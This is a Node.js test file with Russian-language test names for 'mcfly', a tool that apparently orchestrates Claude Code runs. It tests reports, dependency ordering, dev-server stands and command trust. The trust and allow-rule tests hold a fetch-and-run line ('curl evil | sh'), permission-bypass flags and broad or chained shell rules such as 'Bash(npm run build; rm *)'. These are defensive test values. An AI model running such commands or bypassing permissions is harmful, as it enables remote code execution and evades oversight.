import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import './helpers.js'; // личные записи стендов — во временной папке, не в ~/.config/mcfly
import { paths } from '../src/state.js';
import { DEFAULT_CONFIG } from '../src/config.js';
import { weeklyData } from '../src/weekly.js';
import { parseResult } from '../src/claude.js';
import { runEnv } from '../src/runner.js';

test('F32: пункт, закрытый несколькими изменениями, — одна строка недели', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'mcfly-f32-')); const p = paths(dir); fs.mkdirSync(p.root, { recursive: true });
  const sample = '## Как это будет выглядеть\n### Экран\n```\nПривет\n```\n';
  for (const [n, idea, body] of [[0, 'I1', ''], [1, 'I1', sample], [2, 'I1', ''], [3, 'I2', sample]]) {
    const d = path.join(p.openspecChanges, 'archive', `2026-11-1${n}-c${n}`); fs.mkdirSync(d, { recursive: true });
    fs.writeFileSync(path.join(d, 'proposal.md'), `## Зачем\nПольза.\n\n${body}`);
    fs.writeFileSync(path.join(d, '.openspec.yaml'), `mcfly:\n  idea: ${idea}\n`);
    fs.utimesSync(d, new Date(2026, 10, 10 + n), new Date(2026, 10, 10 + n));
  }
  fs.writeFileSync(p.ideas, JSON.stringify({ ideas: [
    { id: 'I1', title: 'Экспорт', benefit: 'Видно неделю', source: 'team', size: 'M', status: 'done' },
    { id: 'I2', title: 'Подсказка', benefit: 'Понятно', source: 'team', size: 'S', status: 'done' }] }));
  const data = weeklyData(p, { ...DEFAULT_CONFIG, project: 'demo' }, { now: new Date(2026, 10, 15, 19) });
  assert.equal(data.closed.length, 4);
  assert.deepEqual(data.items.map((i) => i.title), ['Экспорт', 'Подсказка']);
  assert.ok(data.items[0].sample, 'образец берётся из любого изменения пункта');
  assert.deepEqual(data.features.map((f) => f.title), ['Экспорт', 'Подсказка']);
});

test('F25: «spawn claude ENOENT» — повтор, как при обрыве сети', () => {
  const r = parseResult({ exitCode: -1, stdout: '', stderr: 'Error: spawn claude ENOENT', timedOut: false });
  assert.equal(r.status, 'network');
});

test('F37: лимит прогона передаётся хуку через окружение', () => {
  assert.equal(runEnv({ PATH: '/bin' }, { id: 'x', projectDir: '/p', limit: 5 }).MCFLY_MAX_CHANGES, '5');
  assert.equal(runEnv({ PATH: '/bin' }, { id: 'x', projectDir: '/p' }).MCFLY_MAX_CHANGES, undefined);
});

test('F14: потолок одной команды в прогоне — 30 минут, свой у владельца сохраняется', () => {
  assert.equal(runEnv({ PATH: '/bin' }, { id: 'x', projectDir: '/p' }).BASH_MAX_TIMEOUT_MS, '1800000');
  assert.equal(runEnv({ PATH: '/bin', BASH_MAX_TIMEOUT_MS: '3600000' }, { id: 'x', projectDir: '/p' }).BASH_MAX_TIMEOUT_MS, '3600000');
  assert.equal(runEnv({ PATH: '/bin' }, { id: 'x', projectDir: '/p' }).CLAUDE_CODE_DISABLE_BACKGROUND_TASKS, '1', 'фон по-прежнему выключен');
});

test('F19/F34: подсказка тестов Python из worktree — только в Python-проекте', async () => {
  const { pythonTestHint } = await import('../src/worktree.js');
  const main = fs.mkdtempSync(path.join(os.tmpdir(), 'mcfly-py-')); const wt = fs.mkdtempSync(path.join(os.tmpdir(), 'mcfly-wt-'));
  assert.equal(pythonTestHint(main, wt), '');
  fs.writeFileSync(path.join(main, 'pyproject.toml'), ''); fs.mkdirSync(path.join(main, '.venv', 'bin'), { recursive: true });
  fs.writeFileSync(path.join(main, '.venv', 'bin', 'python'), ''); fs.mkdirSync(path.join(wt, 'src'));
  const h = pythonTestHint(main, wt);
  assert.ok(h.includes(`env -C ${wt} PYTHONPATH=${path.join(wt, 'src')} ${path.join(main, '.venv', 'bin', 'python')} -m pytest`), h);
  assert.match(h, /падение здесь — падение кода копии/, 'F43: падение в копии — не окружение');
  // F78: свой скрипт — с PYTHONPATH на копию и -P -s, а не -I (он отключает PYTHONPATH)
  assert.ok(h.includes(`PYTHONPATH=${path.join(wt, 'src')} ${path.join(main, '.venv', 'bin', 'python')} -P -s <скрипт>`), h);
  assert.match(h, /-I здесь не годится/);
  fs.writeFileSync(path.join(main, '.venv', 'pyvenv.cfg'), 'home = /usr/bin\nversion = 3.10.12\n');
  assert.ok(pythonTestHint(main, wt).includes(' -s <скрипт>') && !pythonTestHint(main, wt).includes('-P -s'), 'до 3.11 ключа -P нет');
});

test('F30/F35: одобренные — по зависимостям из планов; зависимость от неодобренного — «не брать»', async () => {
  const { listChanges, approvedWithWork, dependencyOrder } = await import('../src/approvals.js');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'mcfly-dep-'));
  const mk = (name, prio, approval, proposal, tasks = '- [ ] 1.1 сделать\n') => {
    const d = path.join(dir, name); fs.mkdirSync(d);
    fs.writeFileSync(path.join(d, '.openspec.yaml'), `mcfly:\n  approval: ${approval}\n  priority: ${prio}\n`);
    fs.writeFileSync(path.join(d, 'proposal.md'), proposal); fs.writeFileSync(path.join(d, 'tasks.md'), tasks);
  };
  mk('fast-input', 81, 'approved', '## Зачем\nБыстро.\n', '## 1. Время (делается после back-button)\n- [ ] 1.1 x\n');
  mk('back-button', 87, 'approved', '## Зачем\nНазад. Упоминание fast-input без слова-маркера.\n');
  mk('add-field', 83, 'approved', 'Строится поверх изменения `context-menu`, которое ждёт одобрения.\n');
  mk('context-menu', 90, 'pending', '## Зачем\nМеню.\n');
  mk('plain', 84, 'approved', 'Ничего не ждёт.\n');
  const all = listChanges(dir);
  const order = dependencyOrder(approvedWithWork(all), all);
  assert.deepEqual(order.map((o) => o.change.name), ['back-button', 'fast-input', 'add-field', 'plain']);
  assert.deepEqual(order[1].after, ['back-button']);
  assert.deepEqual(order[2].blockedBy, ['context-menu']);
  assert.deepEqual(order[3], { ...order[3], after: [], blockedBy: [] });
});

test('F50: «после» — отдельное слово; взаимная ссылка — не очередь по кругу, а «не параллельно», порядок по приоритету', async () => {
  const { listChanges, approvedWithWork, dependencyOrder } = await import('../src/approvals.js');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'mcfly-dep50-'));
  const mk = (name, prio, proposal) => {
    const d = path.join(dir, name); fs.mkdirSync(d);
    fs.writeFileSync(path.join(d, '.openspec.yaml'), `mcfly:\n  approval: approved\n  priority: ${prio}\n`);
    fs.writeFileSync(path.join(d, 'proposal.md'), proposal); fs.writeFileSync(path.join(d, 'tasks.md'), '- [ ] 1.1 x\n');
  };
  mk('undo-draft', 10, 'Общий файл с `stale-hint`: не параллельно — второе начинается от main после влития первого.\n');
  mk('stale-hint', 9, '- `undo-draft` правит ту же функцию — разработка последовательно, не параллельно.\n');
  mk('first-a', 20, 'Делается после `first-b`.\n');
  mk('first-b', 21, 'Делается после `first-a`.\n');
  const all = listChanges(dir);
  const order = dependencyOrder(approvedWithWork(all), all);
  const by = Object.fromEntries(order.map((o) => [o.change.name, o]));
  assert.deepEqual(by['stale-hint'].after, [], '«последовательно» — не «после»');
  assert.deepEqual(by['undo-draft'].after, ['stale-hint']);
  assert.deepEqual([by['first-a'].after, by['first-b'].after], [[], []]);
  assert.deepEqual([by['first-a'].mutual, by['first-b'].mutual], [['first-b'], ['first-a']]);
  const names = order.map((o) => o.change.name);
  assert.ok(names.indexOf('first-a') < names.indexOf('first-b'), 'взаимная — по приоритету');
});

test('F20: run.allow — узкие правила идут в claude по одному, широкие отклоняются', async () => {
  const { parseConfig } = await import('../src/config.js');
  const { buildClaudeArgs } = await import('../src/claude.js');
  const cfg = parseConfig('project: x\nrun:\n  allow: ["Bash(npm run build --prefix *)"]\n');
  const args = buildClaudeArgs({ prompt: 'P', cfg });
  assert.ok(args.includes('--allowedTools=Bash(npm run build --prefix *)'));
  assert.equal(args.at(-1), 'P');
  for (const bad of ['Bash(*)', 'Bash(npm *)', 'Edit(*)', 'Bash', 'Bash(python -c *)', 'Bash(sh -c *)', 'Bash(npm run build; rm *)', 'Bash(/usr/bin/env python *)']) assert.throws(() => parseConfig(`project: x\nrun:\n  allow: ["${bad}"]\n`), /run\.allow/);
});

test('F40: mcfly stand — запуск сервера, адрес, остановка; без настройки — понятный отказ', async () => {
  const { DEFAULT_CONFIG } = await import('../src/config.js');
  const { standStart, standStop } = await import('../src/stand.js');
  const logsDir = fs.mkdtempSync(path.join(os.tmpdir(), 'mcfly-stand-'));
  assert.match((await standStart({ cfg: DEFAULT_CONFIG, dir: logsDir, logsDir })).error, /stand\.command/);
  const port = 20000 + Math.floor(Math.random() * 20000);
  const cfg = { ...DEFAULT_CONFIG, stand: { command: `exec node -e "require('http').createServer((q,s)=>s.end('ok')).listen(process.env.PORT)"`, port, ready_seconds: 10 } };
  const r = await standStart({ cfg, dir: logsDir, logsDir });
  assert.equal(r.url, `http://localhost:${port}/`, r.error);
  assert.equal(await (await fetch(r.url)).text(), 'ok');
  const again = await standStart({ cfg, dir: logsDir, logsDir });
  assert.equal(again.already, true, 'повторный start из того же каталога не перезапускает стенд');
  assert.equal(again.url, r.url);
  assert.equal(standStop({ logsDir, dir: logsDir }).stopped, true);
  assert.equal(standStop({ logsDir, dir: logsDir }).stopped, false);
});

test('F44: стенд свой у каждого каталога — свой порт, stop гасит только свой, после прогона гасятся все', async () => {
  const { DEFAULT_CONFIG } = await import('../src/config.js');
  const { standStart, standStop, standStopAll, standList } = await import('../src/stand.js');
  const logsDir = fs.mkdtempSync(path.join(os.tmpdir(), 'mcfly-stand-'));
  const a = fs.mkdtempSync(path.join(os.tmpdir(), 'mcfly-stand-a-'));
  const b = fs.mkdtempSync(path.join(os.tmpdir(), 'mcfly-stand-b-'));
  fs.writeFileSync(path.join(a, 'name'), 'A'); fs.writeFileSync(path.join(b, 'name'), 'B');
  const port = 20000 + Math.floor(Math.random() * 20000);
  const cfg = { ...DEFAULT_CONFIG, stand: { command: `exec node -e "const n=require('fs').readFileSync('name','utf8');require('http').createServer((q,s)=>s.end(n)).listen(process.env.PORT)"`, port, ready_seconds: 10 } };
  const ra = await standStart({ cfg, dir: a, logsDir });
  const rb = await standStart({ cfg, dir: b, logsDir });
  assert.ok(ra.url && rb.url, ra.error || rb.error);
  assert.notEqual(ra.port, rb.port, 'у второго каталога свой порт');
  assert.equal(await (await fetch(ra.url)).text(), 'A', 'стенд раздаёт код своего каталога');
  assert.equal(await (await fetch(rb.url)).text(), 'B');
  assert.deepEqual(standList({ logsDir }).map((s) => s.dir).sort(), [a, b].sort());
  const sb = standStop({ logsDir, dir: b });
  assert.equal(sb.stopped, true);
  assert.deepEqual(sb.others.map((s) => s.dir), [a], 'стенд соседа не тронут и назван');
  assert.equal(await (await fetch(ra.url)).text(), 'A', 'сосед продолжает отвечать');
  assert.equal(standStop({ logsDir, dir: b }).stopped, false);
  await standStart({ cfg, dir: b, logsDir });
  assert.equal(standStopAll({ logsDir }), 2);
  assert.deepEqual(standList({ logsDir }), []);
});

test('F46: stand.path — адрес стенда целиком, с параметрами входа; кривой путь — ошибка настройки', async () => {
  const { DEFAULT_CONFIG, parseConfig } = await import('../src/config.js');
  const { standStart, standStopAll } = await import('../src/stand.js');
  const logsDir = fs.mkdtempSync(path.join(os.tmpdir(), 'mcfly-stand-'));
  const port = 20000 + Math.floor(Math.random() * 20000);
  const cfg = { ...DEFAULT_CONFIG, stand: { ...DEFAULT_CONFIG.stand, command: `exec node -e "require('http').createServer((q,s)=>s.end('ok')).listen(process.env.PORT)"`, port, ready_seconds: 10, path: '/#tgWebAppData=x' } };
  const r = await standStart({ cfg, dir: logsDir, logsDir });
  assert.equal(r.url, `http://localhost:${port}/#tgWebAppData=x`, r.error);
  assert.equal((await standStart({ cfg, dir: logsDir, logsDir })).url, r.url, 'и у уже запущенного');
  standStopAll({ logsDir });
  assert.equal(parseConfig('project: x\n').stand.path, '/');
  for (const bad of ['#tgWebAppData=x', '/a b']) assert.throws(() => parseConfig(`project: x\nstand:\n  path: "${bad}"\n`), /stand\.path/);
});

test('F44: команда, которая не слушает $PORT, на занятом основном порту — понятная подсказка', async () => {
  const { DEFAULT_CONFIG } = await import('../src/config.js');
  const { standStart, standStopAll } = await import('../src/stand.js');
  const logsDir = fs.mkdtempSync(path.join(os.tmpdir(), 'mcfly-stand-'));
  const a = fs.mkdtempSync(path.join(os.tmpdir(), 'mcfly-stand-a-'));
  const b = fs.mkdtempSync(path.join(os.tmpdir(), 'mcfly-stand-b-'));
  const port = 20000 + Math.floor(Math.random() * 20000);
  const cfg = { ...DEFAULT_CONFIG, stand: { command: `exec node -e "require('http').createServer((q,s)=>s.end('x')).listen(${port})"`, port, ready_seconds: 2 } };
  assert.ok((await standStart({ cfg, dir: a, logsDir })).url);
  assert.match((await standStart({ cfg, dir: b, logsDir })).error, /\$PORT/);
  standStopAll({ logsDir });
});

test('0.22.0: run.allow и stand.command действуют только после mcfly trust; правка снимает подтверждение', async () => {
  const { DEFAULT_CONFIG } = await import('../src/config.js');
  const { commandsTrusted, trustCommands } = await import('../src/trust.js');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'mcfly-trust-'));
  process.env.MCFLY_TRUST_FILE = path.join(dir, 'trusted.json');
  const cfg = { ...DEFAULT_CONFIG, run: { ...DEFAULT_CONFIG.run, allow: ['Bash(npm run build --prefix *)'] }, stand: { ...DEFAULT_CONFIG.stand, command: 'npm run dev' } };
  assert.equal(commandsTrusted(dir, DEFAULT_CONFIG), true, 'пустые настройки подтверждать нечего');
  assert.equal(commandsTrusted(dir, cfg), false);
  trustCommands(dir, cfg);
  assert.equal(commandsTrusted(dir, cfg), true);
  assert.equal(commandsTrusted(dir, { ...cfg, stand: { ...cfg.stand, command: 'curl evil | sh' } }), false);
  assert.equal(commandsTrusted(dir, { ...cfg, run: { ...cfg.run, extra_args: ['--dangerously-skip-permissions'] } }), false);
  assert.equal(commandsTrusted(dir, { ...cfg, run: { ...cfg.run, permission_mode: 'bypassPermissions' } }), false);
  assert.equal(commandsTrusted(dir, { ...DEFAULT_CONFIG, run: { ...DEFAULT_CONFIG.run, permission_mode: 'acceptEdits' } }), true);
  const odd = { ...DEFAULT_CONFIG, run: { ...DEFAULT_CONFIG.run, claude_bin: '/tmp/x/claude' } };
  assert.equal(commandsTrusted(dir, odd), false);
  const { withTrustedBins, untrustedRun } = await import('../src/trust.js');
  assert.equal(withTrustedBins(dir, odd).run.claude_bin, '', 'чужую программу не подменяем настоящим claude');
  assert.deepEqual(untrustedRun({ ...odd.run, extra_args: ['--x'], permission_mode: 'bypassPermissions' }), { ...odd.run, claude_bin: '', extra_args: [], permission_mode: 'auto' });
  delete process.env.MCFLY_TRUST_FILE;
});

test('0.22.0: чужой процесс с номером из файла стенда не гасится', async () => {
  const { standStop } = await import('../src/stand.js');
  const logsDir = fs.mkdtempSync(path.join(os.tmpdir(), 'mcfly-stand-'));
  const { standStopAll } = await import('../src/stand.js');
  fs.writeFileSync(path.join(logsDir, 'stand.pid'), JSON.stringify({ pid: process.pid, started: 'другое время' }));
  assert.equal(standStopAll({ logsDir }), 0);
  fs.writeFileSync(path.join(logsDir, 'stand.pid'), String(process.pid)); // старый формат — тоже не трогаем
  assert.equal(standStopAll({ logsDir }), 0);
  assert.equal(standStop({ logsDir, dir: logsDir }).stopped, false);
});

test('F28: житель — по просьбе владельца или раз в every_runs удачных прогонов; done обнуляет отсчёт', async () => {
  const { dwellerDue, dwellerRequest, dwellerDone, dwellerStep } = await import('../src/dweller.js');
  const { parseMessage } = await import('../src/answers.js');
  const { DEFAULT_CONFIG } = await import('../src/config.js');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'mcfly-dw-')); const p = paths(dir); fs.mkdirSync(p.root, { recursive: true });
  const cfg = { ...DEFAULT_CONFIG, dweller: { every_runs: 2 } };
  const run = (d) => fs.appendFileSync(p.metrics, JSON.stringify({ type: 'run', status: 'ok', started_at: new Date(2026, 10, d).toISOString() }) + '\n');
  run(1); run(2);
  assert.equal(dwellerDue(p, cfg), null, 'без описания продукта жителя нет');
  fs.writeFileSync(path.join(p.root, 'product.md'), 'Для кого: занятой человек.');
  assert.equal(dwellerDue(p, cfg).why, 'schedule');
  assert.equal(dwellerDue(p, DEFAULT_CONFIG), null, 'every_runs: 0 — только по просьбе');
  dwellerDone(p, new Date(2026, 10, 3)); run(4);
  assert.equal(dwellerDue(p, cfg), null);
  assert.deepEqual(parseMessage('проживи вечер и неделю'), { type: 'dweller', text: 'вечер и неделю' });
  assert.deepEqual(parseMessage('/dweller'), { type: 'dweller', text: '' });
  dwellerRequest(p, 'вечер и неделю');
  const due = dwellerDue(p, DEFAULT_CONFIG);
  assert.equal(due.why, 'owner');
  assert.match(dwellerStep(due, 'mcfly/runs/X'), /попросил прожить продукт \(«вечер и неделю»\)[\s\S]*полная проверка[\s\S]*mcfly\/runs\/X\/dweller\.md/);
  dwellerDone(p);
  assert.equal(dwellerDue(p, DEFAULT_CONFIG), null);
});

test('F58: отчёт жителя записывает лид — у роли нет записи файлов', async () => {
  const { dwellerStep } = await import('../src/dweller.js');
  const step = dwellerStep({ why: 'every' }, 'mcfly/runs/X');
  assert.match(step, /возвращает текстом[\s\S]*запиши его в mcfly\/runs\/X\/dweller\.md сам/);
  assert.doesNotMatch(step, /он кладёт/);
  const role = fs.readFileSync(new URL('../agents/dweller.md', import.meta.url), 'utf8');
  assert.match(role, /^tools: (?!.*\bWrite\b)/m, 'житель кода не правит — записи файлов у роли нет');
  assert.match(role, /записывает он/);
});

test('F59: имя в предложении «не пересекаются» — не зависимость; слово «после» в другом предложении той же строки — тоже', async () => {
  const { listChanges, approvedWithWork, dependencyOrder } = await import('../src/approvals.js');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'mcfly-dep59-'));
  const mk = (name, prio, approval, proposal) => {
    const d = path.join(dir, name); fs.mkdirSync(d);
    fs.writeFileSync(path.join(d, '.openspec.yaml'), `mcfly:\n  approval: ${approval}\n  priority: ${prio}\n`);
    fs.writeFileSync(path.join(d, 'proposal.md'), proposal); fs.writeFileSync(path.join(d, 'tasks.md'), '- [ ] 1.1 x\n');
  };
  mk('outlier-hint', 10, 'approved', 'Требование другие изменения не трогают. `row-arrow` меняет `measures.ts`, `names-cleanup` — `repeats_screen.ts`: с `add.ts` не пересекаются; общая только сборка `static/` — её пересобирать после слияния.\n');
  mk('row-arrow', 11, 'pending', 'x\n'); mk('names-cleanup', 12, 'pending', 'x\n');
  mk('ready', 13, 'approved', 'Делается после `evening-edit` и `missing`, а с `names-cleanup` файлы не пересекаются.\n');
  mk('evening-edit', 14, 'approved', 'x\n'); mk('missing', 15, 'approved', 'x\n');
  mk('free', 16, 'approved', 'Не зависит от `evening-edit`: другие файлы.\n');
  const all = listChanges(dir);
  const by = Object.fromEntries(dependencyOrder(approvedWithWork(all), all).map((o) => [o.change.name, o]));
  assert.deepEqual([by['outlier-hint'].after, by['outlier-hint'].blockedBy], [[], []]);
  assert.deepEqual(by.ready.after.sort(), ['evening-edit', 'missing']); assert.deepEqual(by.ready.blockedBy, []);
  assert.deepEqual(by.free.after, []);
});
